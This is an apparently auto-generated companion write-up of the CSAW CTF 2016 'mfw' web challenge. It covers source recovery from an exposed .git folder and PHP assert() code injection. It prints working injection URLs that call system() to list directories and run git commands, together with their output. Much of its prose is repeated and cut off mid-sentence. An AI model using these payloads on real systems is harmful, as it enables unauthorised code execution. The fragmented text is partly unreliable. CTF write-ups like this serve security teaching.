# mfw (Web, 125pts)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4ED217482F3DAB24`
> Repository: bl4de/ctf
> Original path: 2016/CSAW_CTF_2016/mfw/mfw_web125.md
> Source: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2016/CSAW_CTF_2016/mfw/mfw_web125.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** 2016
**Difficulty:** 

## Description

Hey, I made my first website today. It's pretty cool and web7.9. http://web.chal.csaw.io:8000/

## Concept

Next, I've started to poke around index.php and validation logic, trying to find the way to exploit it with some well crafted payload: Unfortunately, I wasn't able to find any payload working in both assertions. Even if I could break first assertion and successfully insert Directory Traversal payload (like \.\./ or .?/), I got stuck with second assertion. When I stopped for a second to think about the right solution, I've started to think about one particular line: I needed something powerful and something what returns its output without any additional functions like print() or echo (which is, in fact, not a function). And system() was exactly what I was looking for (http://php.net/manual/en

## Objective

Reproduce the documented solution for mfw (Web, 125pts) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Digging into .git folder
- Digging into .git folder (command 2)
- Source code static analysis
- Source code static analysis (command 2)

## Tools

file, git

## Phases

### analysis: Digging into .git folder

Abandoned, readable .git folder is a gold mine. Access to one in this challenge wasn't restricted in any way, I could easily navigate through all folders and files using web browser: But I wanted source code to find out the way to exploit LFI or Directory Traversal, so with little help of my own tool, diggit (https://github.com/bl4de/security-tools/tree/master/diggit) I downloaded sources: I checked the file flag.php (I found commented link to it earlier, when I was checking HTML source of websi

```bash
./diggit.py -u http://web.chal.csaw.io:8000/ -t /Users/bl4de/hacking/ctf/2016/CSAW_CTF_2016/mfw -r true -o 7a0a66bbc50a8fdb83909b79c328bff4596f71ed
```

### analysis: Digging into .git folder (command 2)

Abandoned, readable .git folder is a gold mine. Access to one in this challenge wasn't restricted in any way, I could easily navigate through all folders and files using web browser: But I wanted source code to find out the way to exploit LFI or Directory Traversal, so with little help of my own tool, diggit (https://github.com/bl4de/security-tools/tree/master/diggit) I downloaded sources: I checked the file flag.php (I found commented link to it earlier, when I was checking HTML source of websi

### exploitation: Source code static analysis

Next, I've started to poke around index.php and validation logic, trying to find the way to exploit it with some well crafted payload: Unfortunately, I wasn't able to find any payload working in both assertions. Even if I could break first assertion and successfully insert Directory Traversal payload (like \.\./ or .?/), I got stuck with second assertion. When I stopped for a second to think about the right solution, I've started to think about one particular line: I needed something powerful an

```php
/*
	HTML code here, nothing special, no logic...
*/
```

**Expected:** (PHP 4, PHP 5, PHP 7)
system — Execute an external program and display the output

### exploitation: Source code static analysis (command 2)

Next, I've started to poke around index.php and validation logic, trying to find the way to exploit it with some well crafted payload: Unfortunately, I wasn't able to find any payload working in both assertions. Even if I could break first assertion and successfully insert Directory Traversal payload (like \.\./ or .?/), I got stuck with second assertion. When I stopped for a second to think about the right solution, I've started to think about one particular line: I needed something powerful an

```php
$file = "templates/" . $page . ".php";
```

**Expected:** (PHP 4, PHP 5, PHP 7)
system — Execute an external program and display the output

### exploitation: Exploiting Remote Code Execution with system()

My payloads were pretty simple. To execute ls -lA command in the root directory I've used this one: This causes server to create such line of code: As a result, I got this: EDIT Output from Command Execution actually comes from one or both lines with assert() calls (it depends on usage of "../" in payload and which assertion failed first), not from the first line with $page parameter as I thought. Thanks to Dinesh Kota for pointing this!

Documented artifact:
http://web.chal.csaw.io:8000/?page='.system("cd ../../../; ls -lA;").'about

**Expected:** Output from Command Execution actually comes from one or both lines with assert() calls (it depends on usage of ".

### exploitation: Exploiting Remote Code Execution with system() (command 2)

My payloads were pretty simple. To execute ls -lA command in the root directory I've used this one: This causes server to create such line of code: As a result, I got this: EDIT Output from Command Execution actually comes from one or both lines with assert() calls (it depends on usage of "../" in payload and which assertion failed first), not from the first line with $page parameter as I thought. Thanks to Dinesh Kota for pointing this!

```php
$file = "templates/" . '.system("cd ../../../; ls -lA;").' . ".php";
```

**Expected:** Output from Command Execution actually comes from one or both lines with assert() calls (it depends on usage of ".

### exploitation: Exploiting Remote Code Execution with system() (command 3)

My payloads were pretty simple. To execute ls -lA command in the root directory I've used this one: This causes server to create such line of code: As a result, I got this: EDIT Output from Command Execution actually comes from one or both lines with assert() calls (it depends on usage of "../" in payload and which assertion failed first), not from the first line with $page parameter as I thought. Thanks to Dinesh Kota for pointing this!

Documented artifact:
.dockerenv
bin
boot
dev
etc
home
lib
lib64
media
mnt
opt
proc
root
run
sbin
srv
sys
tmp
usr
var
That file doesn't exist!

**Expected:** Output from Command Execution actually comes from one or both lines with assert() calls (it depends on usage of ".

### analysis: Playing with Git, again

I get back to Git. As I was able to execute any command, I went straight into website folder and checked status of the repository (this is what I put in address bar in Chromium): Bingo! The last one command put in browser's address bar finished the challenge: And here we are: The flag: I had a lot of fun with this challenge, even if it was relatively simple. It contains a lot of obvious vulnerabilities like (potential) LFI with Directory Traversal and (fully exploitable) RCE, but in the end the

Documented artifact:
view-source:http://web.chal.csaw.io:8000/?page='.system("cd /var/www/html/;git status;").'about

### analysis: Playing with Git, again (command 2)

I get back to Git. As I was able to execute any command, I went straight into website folder and checked status of the repository (this is what I put in address bar in Chromium): Bingo! The last one command put in browser's address bar finished the challenge: And here we are: The flag: I had a lot of fun with this challenge, even if it was relatively simple. It contains a lot of obvious vulnerabilities like (potential) LFI with Directory Traversal and (fully exploitable) RCE, but in the end the

Documented artifact:
view-source:http://web.chal.csaw.io:8000/?page='.system("cd /var/www/html/;git diff;").'about

### analysis: Playing with Git, again (command 3)

I get back to Git. As I was able to execute any command, I went straight into website folder and checked status of the repository (this is what I put in address bar in Chromium): Bingo! The last one command put in browser's address bar finished the challenge: And here we are: The flag: I had a lot of fun with this challenge, even if it was relatively simple. It contains a lot of obvious vulnerabilities like (potential) LFI with Directory Traversal and (fully exploitable) RCE, but in the end the

## Source

- Repository: `bl4de/ctf`
- Path: `2016/CSAW_CTF_2016/mfw/mfw_web125.md`
- Commit: `7e48b1a697a898ac7a1e6856a91041afa529a8be`
- URL: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2016/CSAW_CTF_2016/mfw/mfw_web125.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
